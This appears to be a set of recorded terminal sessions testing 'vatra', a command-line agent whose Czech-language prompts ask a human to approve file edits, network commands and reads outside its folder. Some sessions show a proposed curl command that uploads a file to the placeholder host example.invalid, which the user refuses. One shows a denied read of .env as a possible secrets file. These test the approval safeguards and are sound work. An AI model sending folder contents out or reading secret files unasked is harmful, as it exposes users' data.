## 01-help

```text
$ vatra --help
An agent that works in the current folder and asks before anything leaves it

Usage: vatra [OPTIONS] [TASK] [COMMAND]

Commands:
  approve  Decide about a task that waits for approval
  undo     Take back the newest change
  tasks    List tasks
  stop     Stop all running tasks
  models   List models, run the exam, save or remove a key
  doctor   Check the model, the sandbox, the key store and the journal. Changes nothing
  journal  Check the record of what happened
  help     Print this message or the help of the given subcommand(s)

Arguments:
  [TASK]  What to do, for example: vatra "summarize notes.md". Use - to read it from standard input

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help
  -V, --version        Print version

[exit 0, 0.22 s]

$ vatra -h
An agent that works in the current folder and asks before anything leaves it

Usage: vatra [OPTIONS] [TASK] [COMMAND]

Commands:
  approve  Decide about a task that waits for approval
  undo     Take back the newest change
  tasks    List tasks
  stop     Stop all running tasks
  models   List models, run the exam, save or remove a key
  doctor   Check the model, the sandbox, the key store and the journal. Changes nothing
  journal  Check the record of what happened
  help     Print this message or the help of the given subcommand(s)

Arguments:
  [TASK]  What to do, for example: vatra "summarize notes.md". Use - to read it from standard input

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder<0D>
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help
  -V, --version        Print version

[exit 0, 0.19 s]

$ vatra models --help
List models, run the exam, save or remove a key

Usage: vatra models [OPTIONS]

Options:
      --exam               Test the model and give it a grade
      --key <PROVIDER>     Save the key of a provider (anthropic). It is asked for and not shown
      --forget <PROVIDER>  Remove the saved key of a provider
      --model <MODEL>      local, anthropic or anthropic:<id>
      --port <PORT>        Port of a model engine on this computer. Without it, Vatra looks for one
      --json               One JSON object per line on standard output
  -q, --quiet              Only approvals, errors and the result
  -v, --verbose            Also finished steps and the folder
      --plain              No bell. Vatra never uses colour or redraws
      --lang <LANG>        [possible values: sk, cs, en]
  -h, --help               Print help

[exit 0, 0.23 s]

$ vatra undo --help
Take back the newest change

Usage: vatra undo [OPTIONS]

Options:
      --force          Also files that changed since. They are saved first
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help

[exit 0, 0.22 s]

$ vatra approve --help
Decide about a task that waits for approval

Usage: vatra approve [OPTIONS] [ID]

Arguments:
  [ID]  

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help

[exit 0, 0.22 s]

$ vatra --version
vatra 0.1.0

[exit 0, 0.14 s]
```

## 02-usage-errors

```text
$ vatra --bogus
error: unexpected argument '--bogus' found

  tip: to pass '--bogus' as a value, use '-- --bogus'

Usage: vatra [OPTIONS] [TASK] [COMMAND]

For more information, try '--help'.

[exit 64, 0.22 s]

$ vatra --model gpt x
error: invalid value 'gpt' for '--model <MODEL>': use local, anthropic or anthropic:<id>

For more information, try '--help'.

[exit 64, 0.15 s]

$ vatra -q -v x
error: the argument '--quiet' cannot be used with '--verbose'

Usage: vatra --quiet <TASK>

For more information, try '--help'.

[exit 64, 0.14 s]

$ vatra x tasks
Chyba: Zadejte úlohu nebo příkaz, ne obojí.

[exit 64, 0.15 s]

$ vatra ''
Chyba: Úloha je prázdná.

[exit 64, 0.31 s]

$ vatra --key invented-123
Klíč se nikdy nepíše do příkazového řádku. Použijte: vatra models --key anthropic

[exit 64, 0.12 s]

$ vatra --lang de x
error: invalid value 'de' for '--lang <LANG>'
  [possible values: sk, cs, en]

For more information, try '--help'.

[exit 64, 0.22 s]

$ vatra undoo
Chyba: V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.

[exit 1, 0.15 s]
```

## 03-first-start-no-model

```text
$ vatra 'do it'
Chyba: V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.

[exit 1, 0.23 s]

$ vatra
Napište úlohu a stiskněte Enter. Prázdný řádek ukončí program. Každá úloha začíná znovu.
>>> keys 'hello\n' at 0.1 s
hello
Chyba: V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.
Napište úlohu a stiskněte Enter. Prázdný řádek ukončí program. Každá úloha začíná znovu.
>>> keys '\n' at 0.2 s


[exit 1, 0.19 s]

$ vatra doctor
Model: V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.
Izolace: funguje. Příkazy běží odděleně.
Úložiště klíčů: systémové úložiště klíčů nelze použít: it did not answer as expected
Deník: zatím žádný

[exit 1, 0.95 s]

$ vatra models
V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.
systémové úložiště klíčů nelze použít: it did not answer as expected

[exit 0, 0.15 s]
```

## 04-port-closed

```text
$ vatra --port 1 'do it'
Chyba: model není dostupný: error sending request

[exit 1, 0.2 s]

$ vatra --model anthropic 'do it'
Chyba: model není dostupný: the key store of the system cannot be used: it did not answer as expected

[exit 1, 0.12 s]

$ vatra --model anthropic --port 1 'do it'
Chyba: Volba --port platí jen pro model v tomto počítači.

[exit 1, 0.23 s]
```

## 05-normal-task

```text
$ vatra 'do it'
Model: scripted
Čtení notes.md
odpověď: It is a meeting.
odpověď: The budget is 40 euro.
Hotovo.

[exit 0, 0.56 s]
```

## 06-long-answer

```text
$ vatra 'do it'
Model: scripted
odpověď: The meeting was about the budget.
odpověď: The budget is 40 euro, e.g. for food.
odpověď: Three points follow:
odpověď: 1.
odpověď: Book the room.
odpověď: 2.
odpověď: Send the invitation.
odpověď: 3.
odpověď: Bring 2.5 kg of coffee.
odpověď: ` ` `
odpověď: cp notes.md notes.bak
odpověď: ` ` `

~~ 2.1 s with no output ~~
odpověď: This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps goi
odpověď: ng on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on
odpověď: That is all.
Hotovo.

[exit 0, 4.28 s]
```

## 07-bare-prompt

```text
$ vatra
Napište úlohu a stiskněte Enter. Prázdný řádek ukončí program. Každá úloha začíná znovu.
>>> keys 'sumarize\x7f\x7f\x7f\x7fmarize notes.md\n' at 0.2 s
sumarize<08> <08><08> <08><08> <08><08> <08>marize notes.md
Model: scripted
odpověď: First.
Hotovo.
Napište úlohu a stiskněte Enter. Prázdný řádek ukončí program. Každá úloha začíná znovu.
>>> keys 'again\n' at 0.5 s
again
Model: scripted
odpověď: Second.
Hotovo.
Napište úlohu a stiskněte Enter. Prázdný řádek ukončí program. Každá úloha začíná znovu.
>>> keys '\n' at 0.8 s


[exit 0, 0.82 s]
```

## 08-slow-model

```text
$ vatra 'do it'
Model: scripted

~~ 30.0 s with no output ~~
Stále pracuji.

~~ 30.1 s with no output ~~
Stále pracuji.

~~ 4.9 s with no output ~~
odpověď: Here at last.
Hotovo.

[exit 0, 65.6 s]
```

## 09-slow-stream

```text
$ vatra 'do it'
Model: scripted

~~ 2.1 s with no output ~~
odpověď: The answer starts and then

~~ 5.0 s with no output ~~
odpověď: pauses for a while

~~ 30.1 s with no output ~~
Stále pracuji.

~~ 2.9 s with no output ~~
odpověď: and ends here.
Hotovo.

[exit 0, 40.57 s]
```

## 10-approve-edit

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 1.0 s
ano
Schváleno.
Úprava .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 1.24 s]
```

## 11-approve-edit-multiline

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 6, odstraněné: 1
Odstraní: export PORT=80
Přidá, řádek 1 z 6: export PORT=443
Přidá, řádek 2 z 6: export HOST=a.invalid
Přidá, řádek 3 z 6: 
Přidá, řádek 4 z 6: if true; then
Přidá, řádek 5 z 6: [8 mezer]echo ready
Přidá, řádek 6 z 6: fi
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'více\n' at 1.0 s
více
Soubor: WORK/.envrc
Odstraní: export PORT=80
Přidá, řádek 1 z 6: export PORT=443
Přidá, řádek 2 z 6: export HOST=a.invalid
Přidá, řádek 3 z 6: 
Přidá, řádek 4 z 6: if true; then
Přidá, řádek 5 z 6: [8 mezer]echo ready
Přidá, řádek 6 z 6: fi
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 1.3 s
ano
Schváleno.
Úprava .envrc, přidané řádky: 6, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 1.46 s]
```

## 12-approve-command

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce spustit příkaz.
Příkaz: curl -s https://example.invalid/status
Složka: WORK
Komu: example.invalid, port 443
Odejde: vše, co příkaz umí přečíst v této složce
Proč se ptáme: potřebuje síť
V úloze se četl cizí obsah: ne
Lze vrátit: ne
Napište spustit, ne nebo více. Potom stiskněte Enter.
>>> keys 'spustit\n' at 0.6 s
spustit
Schváleno.
Spuštění curl -s https://example.invalid/status
Nepodařilo se: Spuštění curl -s https://example.invalid/status
odpověď: Done.
Hotovo.

[exit 0, 2.38 s]
```

## 13-approve-long-command

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce spustit příkaz.
Příkaz: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 znaků není zobrazeno ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Složka: WORK
Komu: example.invalid, port 443
Odejde: vše, co příkaz umí přečíst v této složce
Proč se ptáme: potřebuje síť
V úloze se četl cizí obsah: ne
Lze vrátit: ne
Není vidět všechno. Napište více a zobrazí se celé. Dříve to nelze schválit.
Napište ne nebo více. Potom stiskněte Enter.
>>> keys 'spustit\n' at 0.6 s
spustit
Nepotvrzeno. Nejdřív napište více.
Napište ne nebo více. Potom stiskněte Enter.
>>> keys 'více\n' at 1.0 s
více
Příkaz, řádek 1 z 2: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item
Příkaz, řádek 2 z 2: -054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Složka: WORK
Komu: example.invalid, port 443
Napište spustit, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 1.3 s
ne
Zamítnuto.
Zakázáno: Spuštění printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item-054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload. Důvod: řekli jste ne.
odpověď: Done.
Konec. Jeden krok jste zamítli.

[exit 3, 1.42 s]
```

## 14-approve-outside-read

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce číst soubor mimo složku.
Soubor: TOP/other.txt
Odejde: nic neopustí počítač
Proč se ptáme: soubor je mimo složku
V úloze se četl cizí obsah: ne
Lze vrátit: ano
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.7 s
ano
Schváleno.
Čtení TOP/other.txt
odpověď: Done.
Hotovo.

[exit 0, 0.88 s]
```

## 15-mistyped

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '\n' at 0.8 s

Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'yse\n' at 1.1 s
yse
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'y\n' at 1.4 s
y
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano.\n' at 1.7 s
ano.
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '"ano"\n' at 2.1 s
"ano"
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'yes\n' at 2.5 s
yes
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '  ANO  \n' at 2.8 s
  ANO  
Schváleno.
Úprava .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 3.1 s]
```

## 16-no-diacritics

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.7 s
ano
Schváleno.
Úprava .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 0.86 s]
```

## 18-verb-without-diacritics

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce spustit příkaz.
Příkaz: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 znaků není zobrazeno ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Složka: WORK
Komu: example.invalid, port 443
Odejde: vše, co příkaz umí přečíst v této složce
Proč se ptáme: potřebuje síť
V úloze se četl cizí obsah: ne
Lze vrátit: ne
Není vidět všechno. Napište více a zobrazí se celé. Dříve to nelze schválit.
Napište ne nebo více. Potom stiskněte Enter.
>>> keys 'vice\n' at 0.6 s
vice
Nepotvrzeno.
Napište ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.9 s
ne
Zamítnuto.
Zakázáno: Spuštění printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item-054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload. Důvod: řekli jste ne.
odpověď: Done.
Konec. Jeden krok jste zamítli.

[exit 3, 1.06 s]
```

## 19-refuse

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.7 s
ne
Zamítnuto.
Zakázáno: Úprava .envrc, přidané řádky: 1, odstraněné: 1. Důvod: řekli jste ne.
odpověď: I did not change anything.
Konec. Jeden krok jste zamítli.

[exit 3, 0.83 s]
```

## 20-ctrl-d-at-approval

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '\x04' at 0.7 s
^D<08><08>Bez odpovědi. Zamítnuto.
Zakázáno: Úprava .envrc, přidané řádky: 1, odstraněné: 1. Důvod: řekli jste ne.
odpověď: Done.
Konec. Jeden krok jste zamítli.

[exit 3, 0.74 s]
```

## 21-ctrl-c-approval

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '\x03' at 0.7 s
^CBez odpovědi. Zamítnuto.
Zastaveno.

[exit 130, 0.73 s]
```

## 22-ctrl-c-bare-prompt

```text
$ vatra
Napište úlohu a stiskněte Enter. Prázdný řádek ukončí program. Každá úloha začíná znovu.
>>> keys '\x03' at 0.4 s
^C
[exit 130, 0.4 s]
```

## 23-ctrl-c-model-wait

```text
$ vatra 'do it'
Model: scripted
>>> keys '\x03' at 2.0 s
^CZastaveno.

[exit 130, 2.2 s]
```

## 24-ctrl-c-streaming

```text
$ vatra 'do it'
Model: scripted
odpověď: One sentence.
>>> keys '\x03' at 0.8 s
^Codpověď: Half of the next
Zastaveno.

[exit 130, 1.01 s]
```

## 25-ctrl-c-command

```text
$ vatra 'do it'
Model: scripted
Spuštění sleep 20
>>> keys '\x03' at 3.0 s
^CNepodařilo se: Spuštění sleep 20
Zastaveno.

[exit 130, 3.21 s]
```

## 26-pipe-and-approve-later

```text
$ vatra 'do it'  (no terminal)
[stderr] Model: scripted
[stderr] Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Tady nemá kdo odpovědět, proto se nic neudělalo.
Rozhodněte v terminálu příkazem: vatra approve 1a2c8d43519-2552-0

[exit 2, 0.4 s]

$ vatra tasks
Úloha 1a2c8d43519-2552-0: čeká na schválení. Začátek 2026-12-30 21:21 UTC. do it

[exit 0, 0.48 s]

$ vatra approve  (no terminal)
[stderr] Ke schválení je potřeba terminál. Spusťte v terminálu: vatra approve

[exit 2, 0.18 s]

$ vatra approve 99999
Chyba: taková úloha neexistuje

[exit 1, 0.42 s]

$ vatra approve
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.4 s
ne
Zamítnuto.
Zakázáno: Úprava .envrc, přidané řádky: 1, odstraněné: 1. Důvod: řekli jste ne.
odpověď: Done.
Konec. Jeden krok jste zamítli.

[exit 3, 0.58 s]

$ vatra approve
Chyba: Žádná úloha nečeká na schválení.

[exit 1, 0.27 s]
```

## 27-undo

```text
$ vatra undo
Chyba: není co vrátit

[exit 1, 0.23 s]

$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.5 s
ano
Schváleno.
Úprava .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Changed.
Hotovo.

[exit 0, 0.65 s]

$ vatra undo
Obnoveno: .envrc

[exit 0, 0.27 s]

$ vatra undo
Chyba: není co vrátit

[exit 1, 0.4 s]
```

## 28-undo-changed-since

```text
$ vatra 'do it'
Model: scripted
Úprava notes.md, přidané řádky: 1, odstraněné: 1
odpověď: Changed.
Hotovo.

[exit 0, 0.82 s]

$ echo more >> notes.md

$ vatra undo
Chyba: tyto soubory se mezitím změnily, nic se nevrátilo: notes.md
Chcete-li tyto soubory uložit a přesto obnovit, spusťte: vatra undo --force

[exit 1, 0.39 s]

$ vatra undo --force
Obnoveno: notes.md

[exit 0, 0.41 s]
```

## 29-tasks-stop-journal

```text
$ vatra tasks
Nejsou žádné úlohy.

[exit 0, 0.22 s]

$ vatra journal verify
Deník je celý. Hlava: 0000000000000000000000000000000000000000000000000000000000000000

[exit 0, 0.43 s]

$ vatra 'summarize notes.md'
Model: scripted
odpověď: Short.
Hotovo.

[exit 0, 0.44 s]

$ vatra 'read the other file and tell me everything about it, please, in as much detail as you can manage today'  (no terminal)
[stderr] Model: scripted
[stderr] Je potřeba schválení.
Vatra chce číst soubor mimo složku.
Soubor: TOP/other.txt
Odejde: nic neopustí počítač
Proč se ptáme: soubor je mimo složku
V úloze se četl cizí obsah: ne
Lze vrátit: ano
Tady nemá kdo odpovědět, proto se nic neudělalo.
Rozhodněte v terminálu příkazem: vatra approve 1a2c8d43a4d-258a-0

[exit 2, 0.46 s]

$ vatra tasks
Úloha 1a2c8d43a4d-258a-0: čeká na schválení. Začátek 2026-12-30 21:21 UTC. read the other file and tell me everything about it, please, in as much detail as you can manage tod...
Úloha 1a2c8d438bb-2573-0: hotová. Začátek 2026-12-30 21:21 UTC. summarize notes.md

[exit 0, 0.25 s]

$ vatra stop
Zastavené úlohy: 0

[exit 0, 0.24 s]

$ vatra journal verify
Deník je celý. Hlava: 1e2f1a0604c24903e775364cb17a61a09d2d897557a5b71719f904732f1a807b

[exit 0, 0.19 s]

$ vatra journal verify --head 00
Chyba: chybí konec deníku

[exit 1, 0.23 s]
```

## 30-doctor-models

```text
$ vatra doctor
Model: Model v tomto počítači: scripted (llama-server)
Izolace: funguje. Příkazy běží odděleně.
Úložiště klíčů: systémové úložiště klíčů nelze použít: it did not answer as expected
Deník: zatím žádný

[exit 0, 1.12 s]

$ vatra models
Model v tomto počítači: scripted (llama-server)
Velikost kontextu v tokenech: 8192
Zkouška: nedělal ji. Model pracuje se známkou B.
systémové úložiště klíčů nelze použít: it did not answer as expected

[exit 0, 0.21 s]

$ vatra models --key openai
Chyba: Podporovaný je jen poskytovatel anthropic.

[exit 1, 0.12 s]

$ vatra models --forget openai
Chyba: Podporovaný je jen poskytovatel anthropic.

[exit 1, 0.14 s]

$ vatra models --key anthropic  (no terminal)
[stderr] Chyba: Toto potřebuje terminál. Úlohu přes rouru zadáte příkazem: vatra -

[exit 64, 0.11 s]
```

## 31-exam

```text
$ vatra models --exam
Hotové testy zkoušky: 1
Hotové testy zkoušky: 2
Hotové testy zkoušky: 3
Hotové testy zkoušky: 4
Hotové testy zkoušky: 5
Hotové testy zkoušky: 6
Hotové testy zkoušky: 7
Hotové testy zkoušky: 8
Hotové testy zkoušky: 9
Hotové testy zkoušky: 10
Hotové testy zkoušky: 11
Hotové testy zkoušky: 12
Hotové testy zkoušky: 13
Hotové testy zkoušky: 14
Hotové testy zkoušky: 15
Hotové testy zkoušky: 16
Hotové testy zkoušky: 17
Hotové testy zkoušky: 18
Hotové testy zkoušky: 19
Hotové testy zkoušky: 20
Hotové testy zkoušky: 21
Hotové testy zkoušky: 22
Hotové testy zkoušky: 23
Hotové testy zkoušky: 24
Známka ze zkoušky C. Úspěšné testy: 0 z 24.

[exit 0, 0.62 s]

$ vatra models
Model v tomto počítači: scripted (llama-server)
Velikost kontextu v tokenech: 8192
Známka ze zkoušky C. Úspěšné testy: 0 z 24.
systémové úložiště klíčů nelze použít: it did not answer as expected

[exit 0, 0.14 s]
```

## 32-limit-steps

```text
$ vatra 'do it'
Model: scripted
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Poznámka: Využito je 80 procent limitu: počet kroků.
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Hledání v 
Chyba: úloha dosáhla limitu: počet kroků

[exit 1, 2.8 s]
```

## 33-repeating

```text
$ vatra 'do it'
Model: scripted
Čtení notes.md
Čtení notes.md
Chyba: model stále žádá totéž

[exit 1, 0.78 s]
```

## 34-loading

```text
$ vatra 'do it'
Model: scripted
Chyba: model se ještě načítá. Zkuste to za chvíli.

[exit 1, 0.49 s]
```

## 35-busy-1s

```text
$ vatra 'do it'
Model: scripted
Chyba: příliš mnoho požadavků. Zkuste to za 1 sekundu.

[exit 1, 0.45 s]
```

## 36-busy-3s

```text
$ vatra 'do it'
Model: scripted
Chyba: příliš mnoho požadavků. Zkuste to za 3 sekundy.

[exit 1, 0.46 s]
```

## 37-busy-25s

```text
$ vatra 'do it'
Model: scripted
Chyba: příliš mnoho požadavků. Zkuste to za 25 sekund.

[exit 1, 0.42 s]
```

## 38-busy

```text
$ vatra 'do it'
Model: scripted
Chyba: příliš mnoho požadavků. Zkuste to později.

[exit 1, 0.46 s]
```

## 39-unauthorized

```text
$ vatra 'do it'
Model: scripted
Chyba: klíč chybí nebo nebyl přijat. Uložte ho příkazem: vatra models --key anthropic

[exit 1, 0.45 s]
```

## 40-server-error

```text
$ vatra 'do it'
Model: scripted
Chyba: odpověď nešlo přečíst: status 500

[exit 1, 0.42 s]
```

## 41-garbage

```text
$ vatra 'do it'
Model: scripted
Chyba: odpověď nešlo přečíst: the engine sent data that is not valid

[exit 1, 0.48 s]
```

## 42-cut-off

```text
$ vatra 'do it'
Model: scripted
odpověď: Half a sent
Chyba: odpověď se přerušila

[exit 1, 0.5 s]
```

## 43-too-long

```text
$ vatra 'do it'
Model: scripted
Chyba: rozhovor je pro tento model příliš dlouhý

[exit 1, 0.5 s]
```

## 44-answer-too-long

```text
$ vatra 'do it'
Model: scripted
odpověď: Half
Chyba: odpověď je delší než limit

[exit 1, 0.6 s]
```

## 45-no-answer

```text
$ vatra 'do it'
Model: scripted
Hotovo.

[exit 0, 0.51 s]
```

## 46-denied-and-failed

```text
$ vatra 'do it'
Model: scripted
Zakázáno: Čtení .env. Důvod: soubor může obsahovat tajemství.
Zakázáno: Úprava TOP/other.txt, přidané řádky: 0, odstraněné: 0. Důvod: soubory mimo složku nelze měnit.
Zakázáno: Neznámý nástroj delete. Důvod: takový nástroj neexistuje.
Hledání v 
Spuštění exit 3
Nepodařilo se: Spuštění exit 3
odpověď: That is all.
Hotovo.

[exit 0, 2.3 s]
```

## 47-run-reverted-and-not-undoable

```text
$ vatra 'do it'
Model: scripted
